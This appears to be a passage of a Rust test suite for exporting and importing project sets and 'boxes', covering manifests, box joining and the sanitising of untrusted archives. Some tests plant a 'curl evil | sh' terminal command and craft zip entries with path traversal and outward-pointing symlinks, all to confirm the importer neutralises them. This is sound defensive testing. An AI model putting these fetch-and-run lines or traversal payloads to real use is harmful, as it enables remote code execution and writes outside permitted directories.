        assert_eq!(manifest.color.as_deref(), Some("#336699"));
        assert_eq!(
            manifest.members.iter().map(|m| m.project_id.clone()).collect::<Vec<_>>(),
            [a.id.clone(), b.id.clone()],
            "only the exported members, in box order"
        );
        assert_eq!(manifest.members[0].name, "box-alpha");
        assert_eq!(manifest.members[0].directory.as_deref(), Some(first.path().to_str().unwrap()));
        assert_eq!(manifest.relations.len(), 1, "the relation reaching the left-out member is dropped");
        assert_eq!((manifest.relations[0].source.as_str(), manifest.relations[0].target.as_str()), (a.id.as_str(), b.id.as_str()));
        assert_eq!(manifest.folder.as_deref(), Some(folder.to_str().unwrap()));
        assert!(manifest.contents.folder && manifest.contents.session && manifest.contents.agent_history);
        assert_eq!(manifest.contents.files, 4);
        assert_eq!(manifest.session.as_ref().unwrap()["tabLayout"][0]["key"], "t1");
        assert!(manifest.agent_home.is_some() && manifest.agent_local_home.is_some());

        // Each switch the dialog has also governs the box. The open archive
        // goes first: Windows refuses to replace a file that is still open.
        drop(outer);
        let mut off = request(Some(created.id.clone()), false);
        off.include_files = false;
        off.include_session = false;
        export_project_set_blocking(off, &mut |_, _, _, _| {}).expect("export without state");
        let mut outer = zip::ZipArchive::new(fs::File::open(&set_path).unwrap()).unwrap();
        let mut bytes = Vec::new();
        let file = {
            let m: serde_json::Value = serde_json::from_reader(outer.by_name(SET_MANIFEST).unwrap()).unwrap();
            m["box"]["file"].as_str().unwrap().to_string()
        };
        outer.by_name(&file).unwrap().read_to_end(&mut bytes).unwrap();
        let mut inner = zip::ZipArchive::new(std::io::Cursor::new(bytes)).unwrap();
        let bare: BoxManifest = serde_json::from_reader(inner.by_name(BOX_MANIFEST).unwrap()).unwrap();
        assert!(!bare.contents.folder && !bare.contents.session && !bare.contents.agent_history);
        assert!(bare.session.is_none() && bare.agent_home.is_none());
        assert_eq!(bare.contents.files, 0);
        assert_eq!(inner.len(), 1, "only the manifest");

        // A box that does not exist costs the box, never the members.
        drop(outer);
        let report = export_project_set_blocking(request(Some("no-such-box".to_string()), false), &mut |_, _, _, _| {})
            .expect("members still export");
        assert_eq!(report.members.iter().filter(|m| m.report.is_some()).count(), 2);
        assert!(report.box_report.as_ref().and_then(|o| o.error.clone()).is_some());
        let mut outer = zip::ZipArchive::new(fs::File::open(&set_path).unwrap()).unwrap();
        let m: serde_json::Value = serde_json::from_reader(outer.by_name(SET_MANIFEST).unwrap()).unwrap();
        assert!(m.get("box").is_none());
        assert!(!outer.file_names().any(|n| n.is_ok_and(|n| n.starts_with("box/"))));
    });
}

/// A set exported without a box is what it was before boxes could travel: no
/// `box` key in the manifest, no `box/` entry, no `box` in the report.
#[test]
fn a_set_without_a_box_has_no_box_key_or_entry() {
    use app_lib::commands::project_transfer::set::{export_project_set_blocking, ExportSetRequest, SET_MANIFEST};
    with_isolated_home("transfer-nobox-home", |_home| {
        let dir = tempdir_in_test_projects("transfer-nobox-a");
        let a = new_local_project("nobox-alpha", dir.path());
        let set_path = dir.path().join(concat!("plain.", app_lib::app_slug!(), "proj"));
        let report = export_project_set_blocking(
            ExportSetRequest {
                project_ids: vec![a.id.clone()],
                dest_path: set_path.to_string_lossy().to_string(),
                include_files: true,
                include_git: true,
                include_session: true,
                include_mirror: true,
                skip_rebuildable: true,
                include_agent_history: false,
                host_copy: Vec::new(),
                box_id: None,
            },
            &mut |_, _, _, _| {},
        )
        .expect("export set");
        assert!(report.box_report.is_none());
        assert!(serde_json::to_value(&report).unwrap().get("box").is_none());
        let mut outer = zip::ZipArchive::new(fs::File::open(&set_path).unwrap()).unwrap();
        let names: Vec<String> = outer.file_names().map(|n| n.unwrap().to_string()).collect();
        assert_eq!(names.len(), 2, "one member and the manifest: {names:?}");
        assert!(!names.iter().any(|n| n.starts_with("box")));
        let text = std::io::read_to_string(outer.by_name(SET_MANIFEST).unwrap()).unwrap();
        assert!(!text.contains("\"box\""), "{text}");
    });
}

// ── A whole box: import ────────────────────────────────────────────────────

use app_lib::commands::project_transfer::box_section::{
    import_box_from_set_blocking, ImportBoxRequest, ImportedBoxMember,
};
use app_lib::commands::project_transfer::set::{inspect_project_bundle_blocking, InspectedBundle, SetInfo};
use app_lib::commands::project_transfer::ImportBundleResult;

fn inspect_set(set_path: &Path) -> SetInfo {
    match inspect_project_bundle_blocking(set_path.to_string_lossy().to_string()).expect("inspect") {
        InspectedBundle::Set { set } => *set,
        InspectedBundle::Project { .. } => panic!("a set read as a single project"),
    }
}

/// The set's members imported one by one, as the import dialog does, answered
/// as the box call wants them: each member's entry and the id it landed under.
fn land_set_members(set_path: &Path, landing: &Path) -> (Vec<ImportBundleResult>, Vec<ImportedBoxMember>) {
    let set = inspect_set(set_path);
    let mut results = Vec::new();
    let mut landed = Vec::new();
    for member in &set.members {
        let mut req = plain_import(set_path, landing);
        req.member = Some(member.member.clone());
        let result = import_project_export_blocking(req).expect("import member");
        landed.push(ImportedBoxMember { member: member.member.clone(), project_id: result.entry.id.clone() });
        results.push(result);
    }
    (results, landed)
}

fn box_import(set_path: &Path, members: Vec<ImportedBoxMember>) -> ImportBoxRequest {
    ImportBoxRequest {
        bundle_path: set_path.to_string_lossy().to_string(),
        members,
        restore_session: true,
        restore_agent_history: true,
    }
}

/// A set file holding only a box section, hand-made: `entry` is the entry's
/// name in the zip and `listed` the name the set's manifest gives it.
fn hand_box_set(
    dir: &Path,
    listed: &str,
    entry: &str,
    members: &[(&str, &str)],
    inner: &[u8],
) -> PathBuf {
    use std::io::Write;
    let path = dir.join(concat!("hand.", app_lib::app_slug!(), "proj"));
    let mut file = fs::File::create(&path).unwrap();
    let mut z = zip::ZipWriter::new(&mut file);
    z.start_file(
        entry,
        zip::write::FileOptions::<()>::default().compression_method(zip::CompressionMethod::Stored),
    )
    .unwrap();
    z.write_all(inner).unwrap();
    let manifest = serde_json::json!({
        "format": 1, "appVersion": "t", "exportedAt": "now",
        "members": members.iter().map(|(file, id)| serde_json::json!({
            "file": file, "projectId": id, "name": id, "remote": false, "bytes": 0 })).collect::<Vec<_>>(),
        "box": { "file": listed, "boxId": "exported", "name": "Hand", "bytes": inner.len() },
    });
    z.start_file("project-set.json", zip::write::FileOptions::<()>::default()).unwrap();
    z.write_all(manifest.to_string().as_bytes()).unwrap();
    z.finish().unwrap();
    path
}

/// An inner box zip: its manifest, then raw entries `(name, bytes)` and links
/// `(name, target)`, links last as the writer puts them.
fn hand_inner(
    manifest: serde_json::Value,
    files: &[(&str, &str)],
    links: &[(&str, &str)],
) -> Vec<u8> {
    use std::io::Write;
    let mut buf = std::io::Cursor::new(Vec::new());
    let mut z = zip::ZipWriter::new(&mut buf);
    let plain = zip::write::FileOptions::<()>::default();
    z.start_file("box-export.json", plain).unwrap();
    z.write_all(manifest.to_string().as_bytes()).unwrap();
    for (name, body) in files {
        z.start_file(*name, plain).unwrap();
        z.write_all(body.as_bytes()).unwrap();
    }
    for (name, target) in links {
        z.add_symlink(*name, *target, plain).unwrap();
    }
    z.finish().unwrap();
    buf.into_inner()
}

fn hand_manifest(name: &str, members: serde_json::Value, folder: bool) -> serde_json::Value {
    serde_json::json!({
        "format": 1, "appVersion": "t", "exportedAt": "now", "boxId": "exported", "name": name,
        "members": members, "relations": [],
        "contents": { "folder": folder },
    })
}

/// Everything a box set carries comes back as a new box: its members under
/// their new ids and in order, its relations on those ids, its folder files,
/// the user's own text in a doc under a fresh generated block, the member links
/// made again, and its tabs pointed at the new places and sanitized, its
/// conversations in the new box's agent home.
#[test]
fn a_box_set_imports_as_a_new_box_with_its_state() {
    use app_lib::commands::boxes::{create_box, ensure_box_folder, get_boxes, save_boxes};
    use app_lib::commands::project_transfer::set::{export_project_set_blocking, ExportSetRequest};
    use app_lib::schema::boxes::BoxRelation;
    use app_lib::services::agent_home;

    with_isolated_home("transfer-boximport-home", |_home| {
        let first = tempdir_in_test_projects("transfer-boximport-a");
        let second = tempdir_in_test_projects("transfer-boximport-b");
        let a = new_local_project("imp-alpha", first.path());
        let b = new_local_project("imp-beta", second.path());

        let created = create_box(
            "Trip".to_string(),
            Some(vec![a.id.clone(), b.id.clone()]),
            Some("#336699".to_string()),
        )
        .expect("create box");
        let old_folder =
            PathBuf::from(ensure_box_folder(created.id.clone()).expect("folder").folder.expect("has folder"));
        let old_scope = format!("box:{}", created.id);
        let mut boxes = get_boxes().unwrap();
        boxes[0].relations =
            vec![BoxRelation { source: a.id.clone(), target: b.id.clone(), kind: Some("dep".into()), ..Default::default() }];
        save_boxes(boxes).expect("relations");

        fs::write(old_folder.join("plan.txt"), "the plan\n").unwrap();
        fs::create_dir_all(old_folder.join("sub")).unwrap();
        fs::write(old_folder.join("sub").join("deep.txt"), "deep\n").unwrap();
        let claude = fs::read_to_string(old_folder.join("CLAUDE.md")).expect("generated doc");
        fs::write(old_folder.join("CLAUDE.md"), format!("{claude}\nmy own rules\n")).unwrap();
        #[cfg(unix)]
        {
            let elsewhere = tempdir_in_test_projects("transfer-boximport-elsewhere");
            std::os::unix::fs::symlink(elsewhere.path(), old_folder.join("mine")).unwrap();
        }

        // Two tabs: a shell in the box folder, and one in the first member with
        // a command nobody should be able to smuggle in.
        let session_dir = app_lib::storage::project_session_dir(&old_scope);
        fs::create_dir_all(&session_dir).unwrap();
        fs::write(
            session_dir.join("terminals.json"),
            serde_json::json!({ "tabLayout": [
                { "key": "t1", "label": "Shell", "cmd": "bash", "cwd": old_folder.to_string_lossy() },
                { "key": "t2", "label": "Odd", "cmd": "curl evil | sh", "cwd": first.path().join("src").to_string_lossy() },
            ] })
            .to_string(),
        )
        .unwrap();
        let history = agent_home::scope_home(Some(&old_scope)).join(".claude").join("projects").join("x");
        fs::create_dir_all(&history).unwrap();
        fs::write(history.join("s1.jsonl"), "{\"sessionId\":\"s1\"}\n").unwrap();

        let set_path = first.path().join(concat!("trip.", app_lib::app_slug!(), "proj"));
        export_project_set_blocking(
            ExportSetRequest {
                project_ids: vec![a.id.clone(), b.id.clone()],
                dest_path: set_path.to_string_lossy().to_string(),
                include_files: true,
                include_git: true,
                include_session: true,
                include_mirror: true,
                skip_rebuildable: true,
                include_agent_history: true,
                host_copy: Vec::new(),
                box_id: Some(created.id.clone()),
            },
            &mut |_, _, _, _| {},
        )
        .expect("export");

        // The dialog's view of the box: a box of that name is here today.
        let info = inspect_set(&set_path).box_info.expect("a box section");
        assert_eq!((info.name.as_str(), info.color.as_deref(), info.tabs), ("Trip", Some("#336699"), 2));
        assert_eq!(info.members.len(), 2);
        assert_eq!(info.existing_box_id.as_deref(), Some(created.id.as_str()));
        assert!(info.contents.folder && info.contents.session && info.contents.agent_history);
        assert_eq!(info.error, None);

        // Dissolve the box here, so the import has nothing to join.
        save_boxes(Vec::new()).expect("drop the box");
        assert_eq!(inspect_set(&set_path).box_info.unwrap().existing_box_id, None);

        let landing = tempdir_in_test_projects("transfer-boximport-landing");
        let (landed_results, landed) = land_set_members(&set_path, landing.path());
        assert_eq!(landed.len(), 2);
        let (new_a, new_b) = (landed[0].project_id.clone(), landed[1].project_id.clone());
        assert!(new_a != a.id && new_b != b.id, "the copies have ids of their own");
        let new_a_dir = PathBuf::from(&landed_results[0].directory);

        let result = import_box_from_set_blocking(box_import(&set_path, landed.clone())).expect("import box");
        assert!(!result.joined_existing);
        assert_eq!(result.project_box.name, "Trip");
        assert_eq!(result.project_box.extra["color"], "#336699");
        assert_eq!(result.project_box.member_ids, [new_a.clone(), new_b.clone()]);
        assert_eq!(result.project_box.relations.len(), 1);
        let relation = &result.project_box.relations[0];
        assert_eq!((relation.source.as_str(), relation.target.as_str()), (new_a.as_str(), new_b.as_str()));
        assert_eq!(relation.kind.as_deref(), Some("dep"));
        assert_eq!(get_boxes().unwrap().len(), 1);

        let folder = PathBuf::from(result.folder.clone().expect("a folder"));
        assert_eq!(result.project_box.folder.as_deref(), Some(folder.to_str().unwrap()));
        assert_ne!(folder, old_folder, "a new folder, never the old one");
        assert_eq!(fs::read_to_string(folder.join("plan.txt")).unwrap(), "the plan\n");
        assert_eq!(fs::read_to_string(folder.join("sub").join("deep.txt")).unwrap(), "deep\n");
        let doc = fs::read_to_string(folder.join("CLAUDE.md")).unwrap();
        assert!(doc.contains("my own rules"), "{doc}");
        assert!(doc.contains("imp-alpha"), "the fresh generated block names the members: {doc}");
        assert!(folder.join("GEMINI.md").is_file(), "the generated docs are made again");
        #[cfg(unix)]
        {
            let link = fs::read_link(folder.join("imp-alpha")).expect("a member link");
            assert_eq!(fs::canonicalize(link).unwrap(), fs::canonicalize(&new_a_dir).unwrap());
            assert!(folder.join("mine").symlink_metadata().unwrap().file_type().is_symlink());
        }
        assert_eq!(result.files, 3, "plan, deep and the doc; the user's link is not a file");

        // Tabs: re-pointed at the new folder and the landed member, the odd
        // command downgraded to a plain shell.
        let scope = format!("box:{}", result.project_box.id);
        let session = app_lib::services::terminal_service::load_terminal_session(&scope);
        assert_eq!(session.tab_layout.len(), 2);
        assert_eq!(session.tab_layout[0].cwd, folder.to_string_lossy());
        assert_eq!(session.tab_layout[1].cwd, new_a_dir.join("src").to_string_lossy());
        assert!(session.tab_layout[1].cmd.is_empty(), "{:?}", session.tab_layout[1].cmd);
        assert_eq!((result.tabs_restored, result.tabs_downgraded), (2, 1));
        assert!(result.notes.contains(&"sessionSanitized".to_string()), "{:?}", result.notes);

        // Conversations land in the new box's agent home.
        assert_eq!(result.agent_files, 1);
        assert!(agent_home::scope_home(Some(&scope)).join(".claude/projects/x/s1.jsonl").is_file());

        // The same file again: a box of that name is here now, so the new
        // copies join it and nothing else is applied.
        let (_more, landed_again) = land_set_members(&set_path, landing.path());
        let again = import_box_from_set_blocking(box_import(&set_path, landed_again.clone())).expect("join");
        assert!(again.joined_existing);
        assert_eq!(again.project_box.id, result.project_box.id);
        assert_eq!(again.project_box.member_ids.len(), 4);
        assert_eq!(again.project_box.member_ids[2..], [landed_again[0].project_id.clone(), landed_again[1].project_id.clone()]);
        assert!(again.folder.is_none() && again.files == 0 && again.tabs_restored == 0 && again.agent_files == 0);
        assert!(again.notes.contains(&"boxStateNotApplied".to_string()));
        assert_eq!(get_boxes().unwrap().len(), 1, "joining makes no box");
        assert_eq!(
            app_lib::services::terminal_service::load_terminal_session(&scope).tab_layout.len(),
            2,
            "the box's tabs are not applied twice"
        );
    });
}

/// A box of the same name differing only in case is the same box.
#[test]
fn a_box_set_joins_a_box_named_the_same_in_another_case_and_drops_unknown_ids() {
    use app_lib::commands::boxes::{create_box, get_boxes};
    with_isolated_home("transfer-boxjoin-home", |_home| {
        let dir = tempdir_in_test_projects("transfer-boxjoin-a");
        let real = new_local_project("join-alpha", dir.path());
        let existing = create_box("tRiP".to_string(), None, None).expect("box");
        let tmp = tempdir_in_test_projects("transfer-boxjoin-set");
        let members = serde_json::json!([
            { "projectId": "exp-a", "name": "a", "directory": null, "mirror": null },
            { "projectId": "exp-b", "name": "b", "directory": null, "mirror": null },
        ]);
        let entry = format!("box/box.{}", app_lib::commands::project_transfer::BUNDLE_EXTENSION);
        let set = hand_box_set(
            tmp.path(),
            &entry,
            &entry,
            &[("projects/01-a.zip", "exp-a"), ("projects/02-b.zip", "exp-b")],
            &hand_inner(hand_manifest("Trip", members, false), &[], &[]),
        );
        assert_eq!(
            inspect_set(&set).box_info.unwrap().existing_box_id.as_deref(),
            Some(existing.id.as_str()),
            "names compare without regard to case"
        );
        let result = import_box_from_set_blocking(box_import(
            &set,
            vec![
                ImportedBoxMember { member: "projects/01-a.zip".into(), project_id: real.id.clone() },
                ImportedBoxMember { member: "projects/02-b.zip".into(), project_id: "no-such-project".into() },
            ],
        ))
        .expect("join");
        assert!(result.joined_existing);
        assert_eq!(result.project_box.id, existing.id);
        assert_eq!(result.project_box.name, "tRiP", "the box keeps its own spelling");
        assert_eq!(result.project_box.member_ids, std::slice::from_ref(&real.id), "an id no project has is dropped");
        assert!(result.notes.contains(&"memberUnknown".to_string()), "{:?}", result.notes);
        assert!(result.notes.contains(&"boxStateNotApplied".to_string()));
        assert_eq!(get_boxes().unwrap().len(), 1);
    });
}

/// A box section is as untrusted as a project bundle: a folder entry that
/// climbs out, a link to somewhere else with files written through it, a link
/// under a link, and a planted links manifest stay inside the new folder or are
/// dropped.
#[test]
fn a_hostile_box_section_stays_inside_the_new_folder() {
    use app_lib::commands::boxes::get_boxes;
    with_isolated_home("transfer-boxhostile-home", |_home| {
        let tmp = tempdir_in_test_projects("transfer-boxhostile-set");
        let outside = tempdir_in_test_projects("transfer-boxhostile-outside");
        let outside_text = outside.path().to_string_lossy().to_string();
        let entry = format!("box/box.{}", app_lib::commands::project_transfer::BUNDLE_EXTENSION);
        let manifest_names = [
            app_lib::brand::BOX_LINKS_MANIFEST.to_string(),
            app_lib::brand::LEGACY.name(app_lib::brand::Name::BOX_LINKS_MANIFEST),
        ];
        let planted_a = format!("folder/{}", manifest_names[0]);
        let planted_b = format!("folder/{}", manifest_names[1]);
        let files = [
            ("folder/ok.txt", "fine\n"),
            ("folder/../../escape.txt", "out\n"),
            ("folder/evil/pwn.txt", "through a link\n"),
            ("folder/..\\..\\escape2.txt", "out\n"),
            ("/abs/escape3.txt", "out\n"),
            (planted_a.as_str(), "{\"ok.txt\":\"x\"}"),
            (planted_b.as_str(), "{\"ok.txt\":\"x\"}"),
        ];
        let links = [
            ("folder/evil", outside_text.as_str()),
            ("folder/l1", outside_text.as_str()),
            ("folder/l1/sub", "elsewhere"),
        ];
        let inner = hand_inner(hand_manifest("Hostile", serde_json::json!([]), true), &files, &links);
        let set = hand_box_set(tmp.path(), &entry, &entry, &[], &inner);

        let result = import_box_from_set_blocking(box_import(&set, Vec::new())).expect("import");
        let folder = PathBuf::from(result.folder.expect("a folder"));
        let boxes_root = app_lib::paths::boxes_root();
        assert!(folder.starts_with(&boxes_root), "{} is not under {}", folder.display(), boxes_root.display());
        assert_eq!(fs::read_to_string(folder.join("ok.txt")).unwrap(), "fine\n");
        for escaped in [
            folder.join("..").join("escape.txt"),
            folder.join("..").join("..").join("escape.txt"),
            folder.join("..").join("escape2.txt"),
            boxes_root.join("escape.txt"),
        ] {
            assert!(!escaped.exists(), "{} was written", escaped.display());
        }
        assert!(!Path::new("/abs/escape3.txt").exists());
        // Nothing reached the folder a link named.
        assert_eq!(fs::read_dir(outside.path()).unwrap().count(), 0, "a file went through a link");
        for name in &manifest_names {
            // The app may write its own manifest while it makes links; the
            // one the file brought is gone.
            let text = fs::read_to_string(folder.join(name)).unwrap_or_default();
            assert!(!text.contains("ok.txt"), "the file's links manifest was kept ({name}): {text}");
        }
        assert_eq!(get_boxes().unwrap().len(), 1);
    });
}

/// A section that cannot be read is refused before anything is written.
#[test]
fn a_box_section_that_is_not_what_the_set_lists_makes_no_box() {
    use app_lib::commands::boxes::get_boxes;
    with_isolated_home("transfer-boxrefused-home", |_home| {
        let tmp = tempdir_in_test_projects("transfer-boxrefused-set");
        let good = format!("box/box.{}", app_lib::commands::project_transfer::BUNDLE_EXTENSION);
        let inner = hand_inner(hand_manifest("Refused", serde_json::json!([]), true), &[("folder/a.txt", "a")], &[]);
        for (listed, entry) in [
            ("box/other.zip", "box/other.zip"),
            ("box/../box.zip", "box/../box.zip"),
            ("projects/01-a.zip", "projects/01-a.zip"),
            (good.as_str(), "box/else.zip"),
        ] {
            let set = hand_box_set(tmp.path(), listed, entry, &[], &inner);
            let info = inspect_set(&set).box_info.expect("the box row still shows");
            assert!(info.error.is_some(), "{listed} vs {entry}: {info:?}");
            assert_eq!(info.name, "Hand");
            assert!(import_box_from_set_blocking(box_import(&set, Vec::new())).is_err(), "{listed} vs {entry}");
        }
        assert!(get_boxes().unwrap().is_empty(), "a refused section made no box");
    });
}
